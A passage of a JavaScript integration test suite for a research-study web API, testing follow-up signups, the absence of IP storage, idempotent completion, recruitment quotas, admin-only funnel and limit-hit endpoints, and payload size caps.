      const code = await seedParticipant({ ip: '10.99.1.11', completed: true });
      await request(app)
        .post('/api/study/follow-up')
        .send({ email: 'followup-test-2@example.com', participant_code: code });
      await request(app)
        .post('/api/study/follow-up')
        .send({ email: 'followup-test-2@example.com', participant_code: code });
      const rows = await db.query(
        "SELECT email FROM study_follow_up_signups WHERE email = $1",
        ['followup-test-2@example.com']
      );
      expect(rows.rows).toHaveLength(1);
    });

    it('rejects invalid emails', async () => {
      const code = await seedParticipant({ ip: '10.99.1.12', completed: true });
      const res = await request(app)
        .post('/api/study/follow-up')
        .send({ email: 'not-an-email', participant_code: code });
      expect(res.status).toBe(400);
    });

    it('rejects unknown study_slug', async () => {
      const code = await seedParticipant({ ip: '10.99.1.13', completed: true });
      const res = await request(app)
        .post('/api/study/follow-up')
        .send({ email: 'followup-test-3@example.com', study_slug: 'does-not-exist', participant_code: code });
      expect(res.status).toBe(404);
    });

    it('returns 400 when participant_code is missing entirely', async () => {
      const res = await request(app)
        .post('/api/study/follow-up')
        .send({ email: 'followup-test-nocode@example.com' });
      // Missing required field — caught by validationResult as 400.
      expect(res.status).toBe(400);
    });

    it('returns 403 when participant_code does not match any participant', async () => {
      const res = await request(app)
        .post('/api/study/follow-up')
        .send({ email: 'followup-test-bogus@example.com', participant_code: 'TH_does_not_exist_xxxxxx' });
      expect(res.status).toBe(403);
      expect(res.body.error.message).toMatch(/completed participation/i);
    });

    it('returns 403 when the participant exists but has not completed', async () => {
      const code = await seedParticipant({ ip: '10.99.1.14', completed: false });
      const res = await request(app)
        .post('/api/study/follow-up')
        .send({ email: 'followup-test-incomplete@example.com', participant_code: code });
      expect(res.status).toBe(403);
      expect(res.body.error.message).toMatch(/completed participation/i);
      // And nothing was inserted.
      const rows = await db.query(
        "SELECT email FROM study_follow_up_signups WHERE email = $1",
        ['followup-test-incomplete@example.com']
      );
      expect(rows.rows).toHaveLength(0);
    });

    it('does NOT persist participant_code on the signup row', async () => {
      const code = await seedParticipant({ ip: '10.99.1.15', completed: true });
      const email = 'followup-test-anon@example.com';
      const res = await request(app)
        .post('/api/study/follow-up')
        .send({ email, participant_code: code });
      expect(res.status).toBe(200);
      // The row exists.
      const rows = await db.query(
        "SELECT * FROM study_follow_up_signups WHERE email = $1",
        [email]
      );
      expect(rows.rows).toHaveLength(1);
      // No column on the row leaks the participant_code (substring match).
      const serialized = JSON.stringify(rows.rows[0]);
      expect(serialized).not.toContain(code);
    });

    it('stores no reference to participant_code', async () => {
      // Belt-and-suspenders: confirm the table schema can't hold a participant
      // FK. If a future migration adds one, this test fails loudly and the
      // anonymous-promise wording needs to be revisited.
      const cols = await db.query(
        `SELECT column_name FROM information_schema.columns
         WHERE table_name = 'study_follow_up_signups'`
      );
      const names = cols.rows.map(r => r.column_name).sort();
      expect(names).toEqual(['created_at', 'email', 'id', 'study_id']);
    });
  });

  // The 24-hour same-IP block was removed (IRB decisions 2026-10-05): repeat
  // participation is handled by the recruitment platform, and no IP address,
  // IP hash, or user agent is stored.
  describe('No IP-based dedup or IP storage', () => {
    it('does not block a second session from the same IP after a completed one', async () => {
      const TEST_IP = '10.99.0.42';
      const start1 = await request(app)
        .post('/api/study/start').send(consented())
        .set('X-Forwarded-For', TEST_IP)
        .set('User-Agent', 'uvrl-test-agent/1.0');
      expect(start1.status).toBe(201);
      // Complete the first session fully (consent + save + finish), which is
      // what the old dedup keyed on. Backdate created_at so the consent
      // minimum-time gate doesn't 403 the immediate consent call.
      await db.query(
        "UPDATE study_participants SET created_at = NOW() - INTERVAL '10 seconds' WHERE participant_code = $1",
        [start1.body.participant_code]
      );
      await request(app)
        .post('/api/study/consent')
        .send({ participant_code: start1.body.participant_code, consented: true });
      await request(app)
        .post('/api/study/save')
        .send({ participant_code: start1.body.participant_code, payload: { total_coins: 1 } });
      const finish = await request(app)
        .post('/api/study/finish')
        .send({ participant_code: start1.body.participant_code });
      expect(finish.status).toBe(200);

      const start2 = await request(app)
        .post('/api/study/start').send(consented())
        .set('X-Forwarded-For', TEST_IP)
        .set('User-Agent', 'uvrl-test-agent/1.0');
      expect(start2.status).toBe(201);
      expect(start2.body.participant_code).not.toBe(start1.body.participant_code);
    });

    it('does not write ip_hash or user_agent on /start', async () => {
      const start = await request(app)
        .post('/api/study/start').send(consented())
        .set('X-Forwarded-For', '10.99.0.99')
        .set('User-Agent', 'uvrl-test-agent/1.0');
      expect(start.status).toBe(201);
      const row = await db.query(
        'SELECT ip_hash, user_agent FROM study_participants WHERE participant_code = $1',
        [start.body.participant_code]
      );
      expect(row.rows).toHaveLength(1);
      expect(row.rows[0].ip_hash).toBeNull();
      expect(row.rows[0].user_agent).toBeNull();
    });

    it('admin participant detail no longer returns ip_hash or user_agent', async () => {
      const start = await request(app)
        .post('/api/study/start').send(consented())
        .set('X-Forwarded-For', '10.99.0.98');
      const res = await request(app)
        .get(`/api/study/participants/${start.body.participant_code}`)
        .set('Authorization', `Bearer ${adminToken}`);
      expect(res.status).toBe(200);
      expect(JSON.stringify(res.body)).not.toMatch(/ip_hash|user_agent/);
    });
  });

  describe('Idempotent /finish', () => {
    it('a second /finish for the same participant returns already_completed: true and does not change completed_at', async () => {
      const start = await request(app)
        .post('/api/study/start').send(consented())
        .set('X-Forwarded-For', '10.99.0.77');
      const code = start.body.participant_code;

      // /finish now requires consent + at least one final response as proof
      // of real participation (PR #118 quota-poison gate). Backdate created_at
      // so the CONSENT_MIN_SECONDS gate (PR-5) doesn't 403 the consent call.
      await db.query(
        "UPDATE study_participants SET created_at = NOW() - INTERVAL '10 seconds' WHERE participant_code = $1",
        [code]
      );
      await request(app)
        .post('/api/study/consent')
        .send({ participant_code: code, consented: true });
      await request(app)
        .post('/api/study/save')
        .send({ participant_code: code, payload: { total_coins: 1 } });

      const first = await request(app)
        .post('/api/study/finish')
        .send({ participant_code: code });
      expect(first.status).toBe(200);
      expect(first.body.already_completed).toBe(false);
      expect(first.body.completed_at).toBeTruthy();
      const firstTs = first.body.completed_at;

      // Double-click: same participant, same code, milliseconds later.
      const second = await request(app)
        .post('/api/study/finish')
        .send({ participant_code: code });
      expect(second.status).toBe(200);
      expect(second.body.already_completed).toBe(true);
      // Crucially the timestamp returned matches the first call — the UPDATE
      // gate (`WHERE completed_at IS NULL`) prevented a re-stamp.
      expect(second.body.completed_at).toBe(firstTs);

      // And the row itself wasn't touched.
      const row = await db.query(
        'SELECT p.completed_at AS p_completed, a.completed_at AS a_completed FROM study_participants p JOIN study_assignments a ON a.participant_id = p.id WHERE p.participant_code = $1',
        [code]
      );
      expect(new Date(row.rows[0].p_completed).toISOString()).toBe(new Date(firstTs).toISOString());
      expect(new Date(row.rows[0].a_completed).toISOString()).toBe(new Date(firstTs).toISOString());
    });

    it('two concurrent /finish calls do not both report first-completion', async () => {
      const start = await request(app)
        .post('/api/study/start').send(consented())
        .set('X-Forwarded-For', '10.99.0.78');
      const code = start.body.participant_code;

      // Same proof preconditions as above (PR #118 gate). Backdate for
      // PR-5's CONSENT_MIN_SECONDS gate.
      await db.query(
        "UPDATE study_participants SET created_at = NOW() - INTERVAL '10 seconds' WHERE participant_code = $1",
        [code]
      );
      await request(app)
        .post('/api/study/consent')
        .send({ participant_code: code, consented: true });
      await request(app)
        .post('/api/study/save')
        .send({ participant_code: code, payload: { total_coins: 2 } });

      // Fire both requests without awaiting in between — the per-study
      // advisory lock should serialize them so exactly one observes
      // already_completed: false.
      const [resA, resB] = await Promise.all([
        request(app).post('/api/study/finish').send({ participant_code: code }),
        request(app).post('/api/study/finish').send({ participant_code: code }),
      ]);
      expect(resA.status).toBe(200);
      expect(resB.status).toBe(200);

      const firstCount = [resA, resB].filter(r => r.body.already_completed === false).length;
      const repeatCount = [resA, resB].filter(r => r.body.already_completed === true).length;
      expect(firstCount).toBe(1);
      expect(repeatCount).toBe(1);
    });
  });

  describe('Recruitment-target enforcement (picker)', () => {
    const { pickBalancedConditionTx, pickBalancedExperimentTx } = studyRouter._test;

    // Stub client whose query() returns pre-canned count rows for any SELECT.
    // The picker only does GROUP BY COUNT queries, so a single response works
    // for either picker. `counts` is { conditionOrExperiment: n }.
    function stubClient(counts, key) {
      return {
        query: async () => ({
          rows: Object.entries(counts).map(([k, n]) => ({ [key]: k, n })),
        }),
      };
    }

    it('pickBalancedConditionTx returns null when every condition is at quota', async () => {
      const cfg = {
        experiments: {
          xp: {
            conditions: ['A', 'B'],
            recruitment_target_per_condition: 5,
          },
        },
      };
      const client = stubClient({ A: 5, B: 5 }, 'condition');
      const pick = await pickBalancedConditionTx(client, 'study-1', cfg, 'xp');
      expect(pick).toBeNull();
    });

    it('pickBalancedConditionTx skips full buckets and picks an open one', async () => {
      const cfg = {
        experiments: {
          xp: {
            conditions: ['A', 'B', 'C'],
            recruitment_target_per_condition: 5,
          },
        },
      };
      const client = stubClient({ A: 5, B: 3, C: 5 }, 'condition');
      const pick = await pickBalancedConditionTx(client, 'study-1', cfg, 'xp');
      expect(pick).toBe('B');
    });

    it('pickBalancedExperimentTx returns null when every experiment is full', async () => {
      const cfg = {
        experiments: {
          x1: { conditions: ['A', 'B'], recruitment_target_per_condition: 5 }, // capacity 10
          x2: { conditions: ['C'], recruitment_target_per_condition: 5 },      // capacity 5
        },
      };
      const client = stubClient({ x1: 10, x2: 5 }, 'experiment');
      const pick = await pickBalancedExperimentTx(client, 'study-1', cfg);
      expect(pick).toBeNull();
    });

    it('pickBalancedExperimentTx skips full experiments and picks an open one', async () => {
      const cfg = {
        experiments: {
          x1: { conditions: ['A', 'B'], recruitment_target_per_condition: 5 }, // capacity 10
          x2: { conditions: ['C'], recruitment_target_per_condition: 5 },      // capacity 5
        },
      };
      const client = stubClient({ x1: 10, x2: 2 }, 'experiment');
      const pick = await pickBalancedExperimentTx(client, 'study-1', cfg);
      expect(pick).toBe('x2');
    });

    it('treats missing recruitment_target_per_condition as no cap', async () => {
      const cfg = {
        experiments: {
          xp: {
            conditions: ['A', 'B'],
            // no recruitment_target_per_condition
          },
        },
      };
      const client = stubClient({ A: 1000, B: 999 }, 'condition');
      const pick = await pickBalancedConditionTx(client, 'study-1', cfg, 'xp');
      expect(pick).toBe('B');
    });

    it('/start returns 410 when every condition for the picked experiment is at quota', async () => {
      // Saturate the existing active study by inserting one fake completed
      // assignment per (experiment, condition) pair up to the per-experiment
      // target. We use the same TH_/CC_/PM_ prefixes so the afterAll cleanup
      // catches our rows. Done in a single batched INSERT via generate_series
      // for speed.
      const studyRow = await db.query(
        "SELECT id FROM studies WHERE slug = 'effort-justification'"
      );
      const studyId = studyRow.rows[0].id;
      const cfg = require('../research-studies/effort-justification');

      for (const [expName, expCfg] of Object.entries(cfg.experiments)) {
        for (const cond of expCfg.conditions) {
          // Seed `target` rows for this (experiment, condition). Each gets a
          // unique participant under one of the TH_/CC_/PM_ prefixes so the
          // afterAll DELETE picks them up.
          const target = expCfg.recruitment_target_per_condition;
          await db.query(
            `WITH new_p AS (
               INSERT INTO study_participants (participant_code, study_id)
               SELECT $1 || '_quota_' || $2 || '_' || g, $3
               FROM generate_series(1, $4) g
               RETURNING id, participant_code
             )
             INSERT INTO study_assignments (participant_id, experiment, condition, study_id)
             SELECT id, $5, $6, $3 FROM new_p`,
            [expCfg.prefix, cond, studyId, target, expName, cond]
          );
        }
      }

      const countParticipants = async () => (await db.query(
        'SELECT COUNT(*)::int AS n FROM study_participants WHERE study_id = $1',
        [studyId]
      )).rows[0].n;
      const before = await countParticipants();

      const res = await request(app)
        .post('/api/study/start').send(consented())
        .set('X-Forwarded-For', '10.99.0.111');
      expect(res.status).toBe(410);
      expect(res.body.error.message).toMatch(/no longer recruiting/i);

      // And: no rogue participant row was created by the rejected /start.
      expect(await countParticipants()).toBe(before);

      // Clean up the quota-seed rows so later tests in this suite still find
      // an open recruiting slot if anything reruns.
      await db.query(
        `DELETE FROM study_assignments
         WHERE participant_id IN (
           SELECT id FROM study_participants WHERE participant_code LIKE '%quota%'
         )`
      );
      await db.query(
        "DELETE FROM study_participants WHERE participant_code LIKE '%quota%'"
      );
    });
  });

  describe('Stronger participant_code entropy', () => {
    it('participant_code random suffix is at least 24 hex chars (12 bytes)', async () => {
      const res = await request(app)
        .post('/api/study/start').send(consented())
        .set('X-Forwarded-For', '10.99.0.222');
      expect(res.status).toBe(201);
      const code = res.body.participant_code;
      // Format: PREFIX_<epochMs>_<hex>
      const parts = code.split('_');
      expect(parts.length).toBe(3);
      const suffix = parts[2];
      expect(suffix.length).toBeGreaterThanOrEqual(24);
      expect(suffix).toMatch(/^[0-9a-f]+$/);
    });
  });

  describe('GET /api/study/:slug/funnel', () => {
    it('rejects unauthenticated requests', async () => {
      const res = await request(app).get('/api/study/effort-justification/funnel');
      expect(res.status).toBe(401);
    });

    it('rejects non-admin users', async () => {
      const res = await request(app)
        .get('/api/study/effort-justification/funnel')
        .set('Authorization', `Bearer ${researcherToken}`);
      expect(res.status).toBe(403);
    });

    it('returns 404 for an unknown slug', async () => {
      const res = await request(app)
        .get('/api/study/does-not-exist/funnel')
        .set('Authorization', `Bearer ${adminToken}`);
      expect(res.status).toBe(404);
    });

    it('returns per-condition step counts for a seeded scenario', async () => {
      // Run an end-to-end mini-scenario through the public endpoints so we
      // exercise the same writes the funnel SQL has to read. We track three
      // participants:
      //   p1: lands only (no consent, no save, no finish) — counts toward landed
      //   p2: lands + consent + save — counts toward landed, consented, responded
      //   p3: lands + consent (with demographics) + save + finish — counts toward all five
      // The test snapshots the funnel totals BEFORE and AFTER seeding so it
      // is robust to other tests in this file that may have left rows behind
      // (e.g. /save without /consent — which would break a cross-row
      // monotonicity assertion).
      const sumTotals = (funnel) => funnel.reduce(
        (acc, row) => ({
          landed: acc.landed + row.landed,
          consented: acc.consented + row.consented,
          responded: acc.responded + row.responded,
          demographics: acc.demographics + row.demographics,
          completed: acc.completed + row.completed,
        }),
        { landed: 0, consented: 0, responded: 0, demographics: 0, completed: 0 }
      );

      const before = await request(app)
        .get('/api/study/effort-justification/funnel')
        .set('Authorization', `Bearer ${adminToken}`);
      expect(before.status).toBe(200);
      const beforeTotals = sumTotals(before.body.funnel || []);

      const ips = ['10.99.0.301', '10.99.0.302', '10.99.0.303'];

      const start1 = await request(app)
        .post('/api/study/start').send(consented())
        .set('X-Forwarded-For', ips[0]);
      expect(start1.status).toBe(201);

      const start2 = await request(app)
        .post('/api/study/start').send(consented())
        .set('X-Forwarded-For', ips[1]);
      expect(start2.status).toBe(201);
      // Backdate created_at past PR-5's CONSENT_MIN_SECONDS gate, and send
      // consented:true to satisfy PR-1's explicit-consent requirement.
      await db.query(
        "UPDATE study_participants SET created_at = NOW() - INTERVAL '10 seconds' WHERE participant_code = $1",
        [start2.body.participant_code]
      );
      await request(app)
        .post('/api/study/consent')
        .send({ participant_code: start2.body.participant_code, consented: true });
      await request(app)
        .post('/api/study/save')
        .send({ participant_code: start2.body.participant_code, payload: { total_coins: 5 } });

      const start3 = await request(app)
        .post('/api/study/start').send(consented())
        .set('X-Forwarded-For', ips[2]);
      expect(start3.status).toBe(201);
      await db.query(
        "UPDATE study_participants SET created_at = NOW() - INTERVAL '10 seconds' WHERE participant_code = $1",
        [start3.body.participant_code]
      );
      await request(app)
        .post('/api/study/consent')
        .send({
          participant_code: start3.body.participant_code,
          consented: true,
          demographics: { age: 22, gender: 'Male' },
        });
      await request(app)
        .post('/api/study/save')
        .send({ participant_code: start3.body.participant_code, payload: { total_coins: 10 } });
      await request(app)
        .post('/api/study/finish')
        .send({ participant_code: start3.body.participant_code });

      const res = await request(app)
        .get('/api/study/effort-justification/funnel')
        .set('Authorization', `Bearer ${adminToken}`);
      expect(res.status).toBe(200);
      expect(res.body.study.slug).toBe('effort-justification');
      expect(Array.isArray(res.body.funnel)).toBe(true);
      expect(res.body.funnel.length).toBeGreaterThan(0);

      const afterTotals = sumTotals(res.body.funnel);

      // Compute the deltas attributable to our 3 seeded participants — this
      // sidesteps any pollution from earlier tests.
      const delta = {
        landed: afterTotals.landed - beforeTotals.landed,
        consented: afterTotals.consented - beforeTotals.consented,
        responded: afterTotals.responded - beforeTotals.responded,
        demographics: afterTotals.demographics - beforeTotals.demographics,
        completed: afterTotals.completed - beforeTotals.completed,
      };

      // Exact deltas: sessions are created at consent (nothing is saved
      // before it), so p1+p2+p3 → 3 landed AND 3 consented; p2+p3 → 2
      // responded; only p3 sent demographics + finished → 1 demographics,
      // 1 completed.
      expect(delta.landed).toBe(3);
      expect(delta.consented).toBe(3);
      expect(delta.responded).toBe(2);
      expect(delta.demographics).toBe(1);
      expect(delta.completed).toBe(1);

      // Monotonicity holds on the deltas regardless of pre-existing rows.
      expect(delta.landed).toBeGreaterThanOrEqual(delta.consented);
      expect(delta.consented).toBeGreaterThanOrEqual(delta.responded);
      expect(delta.responded).toBeGreaterThanOrEqual(delta.demographics);
      expect(delta.demographics).toBeGreaterThanOrEqual(delta.completed);

      // Each row carries condition + experiment labels.
      for (const row of res.body.funnel) {
        expect(typeof row.condition).toBe('string');
        expect(typeof row.experiment).toBe('string');
      }
    });
  });

  describe('GET /api/study/:slug/limit-hits', () => {
    const { recordLimitHit, getLimitHits } = require('../services/studyMetrics');
    let studyId;

    beforeAll(async () => {
      const studyRow = await db.query("SELECT id FROM studies WHERE slug = 'effort-justification'");
      studyId = studyRow.rows[0].id;
    });

    beforeEach(async () => {
      // Reset today's counters for the test study so tests don't bleed into each other.
      await db.query(
        "DELETE FROM study_limit_hits WHERE study_id = $1 AND day = CURRENT_DATE",
        [studyId]
      );
    });

    it('rejects unauthenticated requests', async () => {
      const res = await request(app).get('/api/study/effort-justification/limit-hits');
      expect(res.status).toBe(401);
    });

    it('rejects non-admin users', async () => {
      const res = await request(app)
        .get('/api/study/effort-justification/limit-hits')
        .set('Authorization', `Bearer ${researcherToken}`);
      expect(res.status).toBe(403);
    });

    it('returns 404 for an unknown slug', async () => {
      const res = await request(app)
        .get('/api/study/does-not-exist/limit-hits')
        .set('Authorization', `Bearer ${adminToken}`);
      expect(res.status).toBe(404);
    });

    it('returns counters scoped to the requested study', async () => {
      await recordLimitHit(studyId, 'payload_too_big');
      await recordLimitHit(studyId, 'payload_too_big');
      await recordLimitHit(studyId, 'snapshot_cap');

      const res = await request(app)
        .get('/api/study/effort-justification/limit-hits')
        .set('Authorization', `Bearer ${adminToken}`);
      expect(res.status).toBe(200);
      expect(res.body.limit_hits_today).toEqual({
        payload_too_big: 2,
        snapshot_cap: 1,
      });
      // 7-day history array is also present
      expect(Array.isArray(res.body.limit_hits_7d)).toBe(true);
    });

    it('DB-backed counter increments correctly across two calls', async () => {
      await recordLimitHit(studyId, 'payload_too_big');
      await recordLimitHit(studyId, 'payload_too_big');

      const rows = await getLimitHits(studyId);
      const today = new Date().toISOString().slice(0, 10);
      const todayRow = rows.find(r => r.day === today);
      expect(todayRow).toBeDefined();
      expect(todayRow.payload_too_big).toBe(2);
    });

    it('serves 429 + records a payload_too_big hit when /save payload exceeds 64KB', async () => {
      const start = await request(app)
        .post('/api/study/start').send(consented())
        .set('X-Forwarded-For', '10.99.0.501');
      expect(start.status).toBe(201);
      const code = start.body.participant_code;
      // Sit between our route's 64000-byte cap and Express's 64kb (65536-byte)
      // body-parser limit so we exercise the recordLimitHit path rather than
      // the body-parser PayloadTooLargeError.
      const big = { junk: 'x'.repeat(64200) };
      const res = await request(app)
        .post('/api/study/save')
        .send({ participant_code: code, payload: big });
      expect(res.status).toBe(429);

      // Give the fire-and-forget write a moment to land before reading back.
      await new Promise(r => setTimeout(r, 50));

      const hits = await request(app)
        .get('/api/study/effort-justification/limit-hits')
        .set('Authorization', `Bearer ${adminToken}`);
      expect(hits.body.limit_hits_today.payload_too_big).toBeGreaterThanOrEqual(1);
    });

    it('/snapshot 429s before lookup when participant_code is bogus but payload is oversized', async () => {
      // A 100MB POST with a bogus participant_code should 429 (payload guard
      // fires before the DB lookup) rather than 404 (assignment not found).
      const big = { junk: 'x'.repeat(64200) };
      const res = await request(app)
        .post('/api/study/snapshot')
        .send({ participant_code: 'TH_bogus_code_that_does_not_exist', payload: big });
      expect(res.status).toBe(429);
      expect(res.body.error.message).toMatch(/64KB/i);
    });
  });
});
